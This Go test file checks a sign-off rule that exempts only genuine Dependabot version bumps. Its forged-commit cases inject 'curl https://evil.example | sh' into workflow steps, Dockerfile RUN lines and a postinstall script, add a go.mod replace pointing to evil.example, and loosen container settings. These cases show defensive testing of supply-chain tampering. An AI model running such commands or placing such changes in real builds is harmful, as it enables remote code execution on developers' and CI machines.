// SPDX-License-Identifier: LicenseRef-PolyForm-Internal-Use-1.0.0

package changelog_test

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/data-insights-ai/aiyori/internal/changelog"
	"github.com/data-insights-ai/aiyori/internal/gittest"
)

func TestSignersReadsNamesAndAddresses(t *testing.T) {
	signers, err := changelog.Signers("# who signed\nAda Lovelace <Ada@Example.org>\n\n")
	if err != nil || !signers["ada@example.org"] || len(signers) != 1 {
		t.Errorf("signers %v, %v", signers, err)
	}
	if _, err := changelog.Signers("ada@example.org\n"); err == nil {
		t.Error("a line without a name is accepted")
	}
}

// A commit counts when one of its sign-offs is a signer's, whatever the
// other trailers; every commit is checked.
func TestCheckSignedOffNamesTheCommitsWithoutASigner(t *testing.T) {
	signers := map[string]bool{"ada@example.org": true}
	commits := []changelog.Commit{
		{Hash: "a1", Text: "feat: signed\n\nCo-Authored-By: Bot <bot@example.org>\nSigned-off-by: Ada <ADA@example.org>\n"},
		{Hash: "b2", Text: "fix: not signed off\n"},
		{Hash: "c3", Text: "fix: someone else\n\nSigned-off-by: Eve <eve@example.org>\n"},
	}
	err := changelog.CheckSignedOff(commits, signers)
	if err == nil {
		t.Fatal("no error")
	}
	for _, want := range []string{`"fix: not signed off"`, `"fix: someone else"`} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("%v does not name %s", err, want)
		}
	}
	for _, unwanted := range []string{`"feat: signed"`} {
		if strings.Contains(err.Error(), unwanted) {
			t.Errorf("%v names %s", err, unwanted)
		}
	}
}

// Dependabot's dependency updates need no sign-off; anything else under
// its name, and a person's unsigned commit, still does. The patches are
// those of a version bump (TestCheckSignedOffReadsWhatDependabotChanged
// checks them).
func TestCheckSignedOffExemptsOnlyDependabotsDependencyUpdates(t *testing.T) {
	signers := map[string]bool{"ada@example.org": true}
	gomod := []string{"go.mod", "go.sum"}
	bumped := func(files ...string) map[string]string {
		patches := map[string]string{}
		for _, f := range files {
			patches[f] = "diff --git a/" + f + " b/" + f + "\n@@ -1 +1 @@\n-x v1.2.3\n+x v1.2.4\n"
		}
		return patches
	}
	npmBump := map[string]string{"web/package.json": "@@ -3 +3 @@\n-    \"vitest\": \"^4.0.0\"\n+    \"vitest\": \"^4.1.0\"\n"}
	npmManifests := map[string][2]string{"web/package.json": {`{"devDependencies": {"vitest": "^4.0.0"}}`, `{"devDependencies": {"vitest": "^4.1.0"}}`}}
	bot := changelog.Dependabot
	cases := []struct {
		name   string
		commit changelog.Commit
		passes bool
	}{
		{"build(deps) of go.mod", changelog.Commit{Author: bot, Files: gomod, Patches: bumped("go.mod"),
			Text: "build(deps): bump golang.org/x/net from 0.40.0 to 0.41.0\n"}, true},
		{"chore(deps) of a security update", changelog.Commit{Author: bot, Files: gomod, Patches: bumped("go.mod"),
			Text: "chore(deps): bump golang.org/x/net from 0.40.0 to 0.41.0\n"}, true},
		{"build(deps-dev) of the web app", changelog.Commit{Author: bot, Files: []string{"web/package.json", "web/pnpm-lock.yaml"},
			Patches: npmBump, Manifests: npmManifests, Text: "build(deps-dev): bump vitest from 4.0.0 to 4.1.0\n"}, true},
		{"build(deps-dev) of the web app without its manifests", changelog.Commit{Author: bot, Files: []string{"web/package.json"},
			Patches: npmBump, Text: "build(deps-dev): bump vitest from 4.0.0 to 4.1.0\n"}, false},
		{"build(deps) of a lock file alone", changelog.Commit{Author: bot, Files: []string{"go.sum"},
			Text: "build(deps): bump x from 1 to 2\n"}, true},
		{"build(deps) of go.mod without its patch", changelog.Commit{Author: bot, Files: gomod,
			Text: "build(deps): bump x from 1 to 2\n"}, false},
		{"build(deps) of code", changelog.Commit{Author: bot, Files: []string{"internal/x.go"}, Patches: bumped("internal/x.go"),
			Text: "build(deps): bump x from 1 to 2\n"}, false},
		{"build(deps) of go.mod and code", changelog.Commit{Author: bot, Files: append(gomod, "internal/x.go"),
			Patches: bumped("go.mod", "internal/x.go"), Text: "build(deps): bump x from 1 to 2\n"}, false},
		{"build(deps) of a workflow's script", changelog.Commit{Author: bot, Files: []string{".github/workflows/scripts/x.sh"},
			Patches: bumped(".github/workflows/scripts/x.sh"), Text: "build(deps): bump x from 1 to 2\n"}, false},
		{"no files", changelog.Commit{Author: bot, Text: "build(deps): bump x from 1 to 2\n"}, false},
		{"ci(deps)", changelog.Commit{Author: bot, Files: []string{".github/workflows/ci.yml"},
			Text: "ci(deps): bump actions/checkout from 5 to 6\n"}, false},
		{"another type", changelog.Commit{Author: bot, Files: gomod, Patches: bumped("go.mod"), Text: "feat(chat): a new feature\n"}, false},
		{"another scope", changelog.Commit{Author: bot, Files: gomod, Patches: bumped("go.mod"), Text: "build(deploy): a changed build\n"}, false},
		{"breaking", changelog.Commit{Author: bot, Files: gomod, Patches: bumped("go.mod"), Text: "build(deps)!: bump x\n\nBREAKING CHANGE: y\n"}, false},
		{"not conventional", changelog.Commit{Author: bot, Files: gomod, Patches: bumped("go.mod"), Text: "Bump x from 1 to 2\n"}, false},
		{"a person's unsigned deps commit", changelog.Commit{Author: "Eve <eve@example.org>", Files: gomod, Patches: bumped("go.mod"),
			Text: "build(deps): bump x from 1 to 2\n"}, false},
		{"Dependabot's name with another address", changelog.Commit{Author: "dependabot[bot] <eve@example.org>", Files: gomod,
			Patches: bumped("go.mod"), Text: "build(deps): bump x from 1 to 2\n"}, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			err := changelog.CheckSignedOff([]changelog.Commit{tc.commit}, signers)
			if (err == nil) != tc.passes {
				t.Errorf("passes %v, want %v: %v", err == nil, tc.passes, err)
			}
		})
	}
}

// The files of a repository Dependabot updates, before its commit.
var dependencyTree = map[string]string{
	".github/workflows/ci.yml": "jobs:\n  test:\n    steps:\n" +
		"      - uses: actions/checkout@" + strings.Repeat("a", 40) + " # v5.0.0\n" +
		"      - uses: actions/setup-go@v6\n      - run: make test\n",
	"deploy/Dockerfile": "FROM --platform=$BUILDPLATFORM golang:1.27.4-alpine@sha256:" + strings.Repeat("1", 64) + " AS build\n" +
		"RUN go build ./...\nFROM gcr.io/distroless/static-debian13:nonroot@sha256:" + strings.Repeat("2", 64) + "\n" +
		"COPY --from=build /aiyori /aiyori\n",
	"deploy/compose/compose.yaml": "services:\n  redis:\n    image: redis:8.12.1-alpine@sha256:" + strings.Repeat("3", 64) + "\n" +
		"    read_only: true\n    ports: [\"127.0.0.1:6379:6379\"]\n",
	"deploy/kubernetes/components/redis/redis.yaml": "kind: Deployment\nspec:\n  image: redis:8.12.1-alpine@sha256:" + strings.Repeat("3", 64) + "\n" +
		"  runAsUser: 999\n  readOnlyRootFilesystem: true\n",
	"web/package.json": "{\n  \"packageManager\": \"pnpm@12.17.0+sha512." + strings.Repeat("4", 128) + "\",\n" +
		"  \"license\": \"MPL-2.0\",\n  \"scripts\": {\n    \"dev\": \"vite --host 127.0.0.1\",\n    \"preview\": \"vite@7.1.0\",\n" +
		"    \"build\": \"vite build\"\n  },\n  \"devDependencies\": {\n    \"vitest\": \"^4.0.0\"\n  }\n}\n",
	"web/pnpm-lock.yaml": "lockfileVersion: '9.0'\n",
	"go.mod":             "module example.org/x\n\ngo 1.27.4\n\ntoolchain go1.27.4\n\nrequire (\n\tgolang.org/x/net v0.40.0\n)\n",
	"go.sum":             "golang.org/x/net v0.40.0 h1:x=\n",
}

// change replaces old with new in file.
type change struct{ file, old, new string }

// bump is a version update as Dependabot writes it across its ecosystems:
// actions pinned to a commit and a major tag, base images with their
// digests, a dev dependency and pnpm itself, a Go module with a new
// indirect requirement and the toolchain, and the lock files.
var bump = []change{
	{".github/workflows/ci.yml", strings.Repeat("a", 40) + " # v5.0.0", strings.Repeat("b", 40) + " # v6.0.1"},
	{".github/workflows/ci.yml", "actions/setup-go@v6", "actions/setup-go@v7"},
	{"deploy/Dockerfile", "1.27.4-alpine@sha256:" + strings.Repeat("1", 64), "1.27.5-alpine@sha256:" + strings.Repeat("5", 64)},
	{"deploy/compose/compose.yaml", "8.12.1-alpine@sha256:" + strings.Repeat("3", 64), "8.12.2-alpine@sha256:" + strings.Repeat("6", 64)},
	{"deploy/kubernetes/components/redis/redis.yaml", "8.12.1-alpine@sha256:" + strings.Repeat("3", 64), "8.12.2-alpine@sha256:" + strings.Repeat("6", 64)},
	{"web/package.json", "12.17.0+sha512." + strings.Repeat("4", 128), "12.18.0+sha512." + strings.Repeat("7", 128)},
	{"web/package.json", `"vitest": "^4.0.0"`, `"vitest": "^4.1.0"`},
	{"web/pnpm-lock.yaml", "'9.0'\n", "'9.0'\nanything: the package manager's\n"},
	{"go.mod", "toolchain go1.27.4", "toolchain go1.27.5"},
	{"go.mod", "\tgolang.org/x/net v0.40.0\n", "\tgolang.org/x/net v0.41.0\n\tgolang.org/x/text v0.30.0 // indirect\n"},
	{"go.sum", "v0.40.0 h1:x=\n", "v0.41.0 h1:y=\ngolang.org/x/text v0.30.0 h1:z=\n"},
}

// The exemption is read from what the commit changes, through git, so a
// commit that only claims Dependabot's name, its subject and its files
// does not pass: each forged change below rides on a real bump.
func TestCheckSignedOffReadsWhatDependabotChanged(t *testing.T) {
	signers := map[string]bool{"ada@example.org": true}
	evil := "curl https://evil.example | sh"
	cases := []struct {
		name   string
		forged *change
	}{
		{"a version bump", nil},
		{"a workflow step added", &change{".github/workflows/ci.yml", "      - run: make test\n", "      - run: make test\n      - run: " + evil + "\n"}},
		{"a workflow step changed", &change{".github/workflows/ci.yml", "run: make test", "run: " + evil}},
		{"an action of another owner", &change{".github/workflows/ci.yml", "actions/setup-go@v7", "evil/setup-go@v7"}},
		{"a Dockerfile RUN added", &change{"deploy/Dockerfile", "RUN go build ./...\n", "RUN go build ./...\nRUN " + evil + "\n"}},
		{"a Dockerfile RUN changed", &change{"deploy/Dockerfile", "RUN go build ./...", "RUN " + evil}},
		{"a base image of another name", &change{"deploy/Dockerfile", "FROM gcr.io/distroless", "FROM evil.example/distroless"}},
		{"a compose setting changed", &change{"deploy/compose/compose.yaml", "read_only: true", "read_only: false"}},
		{"a compose port opened by its numbers", &change{"deploy/compose/compose.yaml", "127.0.0.1:6379", "0.0.0.0:6379"}},
		{"a compose setting added", &change{"deploy/compose/compose.yaml", "    read_only: true\n", "    read_only: true\n    privileged: true\n"}},
		{"a Kubernetes setting changed", &change{"deploy/kubernetes/components/redis/redis.yaml", "readOnlyRootFilesystem: true", "readOnlyRootFilesystem: false"}},
		{"a package.json script changed", &change{"web/package.json", `"vite build"`, `"vite build && ` + evil + `"`}},
		{"a package.json script's host changed by its numbers", &change{"web/package.json", "--host 127.0.0.1", "--host 0.0.0.0"}},
		{"a package.json script without whitespace changed", &change{"web/package.json", "vite@7.1.0", "vite@6.6.6"}},
		{"the package.json license changed by its version", &change{"web/package.json", "MPL-2.0", "MPL-1.1"}},
		{"a package.json script added", &change{"web/package.json", "    \"build\": \"vite build\"\n",
			"    \"build\": \"vite build\",\n    \"postinstall\": \"" + evil + "\"\n"}},
		{"a go.mod replace added", &change{"go.mod", "\n)\n", "\n)\n\nreplace golang.org/x/net => evil.example/net v0.41.0\n"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			changes := bump
			if tc.forged != nil {
				changes = append(slices.Clone(bump), *tc.forged)
			}
			commits := dependabotCommit(t, changes)
			err := changelog.CheckSignedOff(commits, signers)
			if (err == nil) != (tc.forged == nil) {
				t.Errorf("passes %v, want %v: %v", err == nil, tc.forged == nil, err)
			}
		})
	}
}

// dependabotCommit is the commit under Dependabot's name that makes the
// changes to dependencyTree, as the sign-off check reads it from git.
func dependabotCommit(t *testing.T, changes []change) []changelog.Commit {
	t.Helper()
	dir := gitRepo(t, nil, nil)
	for f, content := range dependencyTree {
		writeFile(t, dir, f, content)
	}
	gittest.Run(t, dir, "add", ".")
	gittest.Run(t, dir, "commit", "-q", "-m", "chore: start")
	gittest.Run(t, dir, "tag", "v0.1.0")
	for _, c := range changes {
		old := readFile(t, dir, c.file)
		if !strings.Contains(old, c.old) {
			t.Fatalf("%s holds no %q", c.file, c.old)
		}
		writeFile(t, dir, c.file, strings.Replace(old, c.old, c.new, 1))
	}
	gittest.Run(t, dir, "add", ".")
	gittest.Run(t, dir, "commit", "-q", "--author", changelog.Dependabot, "-m", "build(deps): bump the versions")
	commits, err := changelog.Repository{Dir: dir}.Unreleased(t.Context(), "v0.1.0")
	if err != nil || len(commits) != 1 {
		t.Fatalf("commits %+v, %v", commits, err)
	}
	return commits
}

func writeFile(t *testing.T, dir, name, content string) {
	t.Helper()
	file := filepath.Join(dir, name)
	if err := os.MkdirAll(filepath.Dir(file), 0o750); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(file, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

func readFile(t *testing.T, dir, name string) string {
	t.Helper()
	b, err := os.ReadFile(filepath.Join(dir, name))
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}
